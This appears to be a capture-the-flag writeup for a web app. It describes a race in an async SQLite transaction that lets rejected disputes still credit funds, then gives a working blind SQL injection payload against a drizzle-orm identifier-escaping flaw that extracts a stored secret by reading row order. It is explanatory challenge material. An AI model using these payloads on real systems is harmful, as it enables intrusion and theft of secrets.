# Writeup

Two rejected disputes still commit their provisional credits because the SQLite transaction commits when its async callback first awaits. A fresh account can use the resulting balance to buy the compliance bond:

```text
POST /api/disputes  {"merchant":"northwind", "amount":400}
POST /api/disputes  {"merchant":"acme-freight", "amount":400}
POST /api/listings/compliance-bond/buy
```

The audit export also uses the vulnerable `sort` parameter as a SQL identifier. In `drizzle-orm@0.45.1`, SQLite's `escapeName` does not escape embedded double quotes (GHSA-gpj5-g38j-94v9 / CVE-2026-39356, fixed in 0.45.2). This payload makes row ordering reveal whether the first secret character is greater than 77:

```text
sort=account_id" ASC, CASE WHEN ((SELECT unicode(substr(secret,1,1)) FROM vault WHERE label='arbitration-key') > 77) THEN id ELSE -id END ASC --
```

Compare the first and last returned row IDs. `rows[0].id < rows[-1].id` means the condition was true. Binary-search character values to recover the secret.
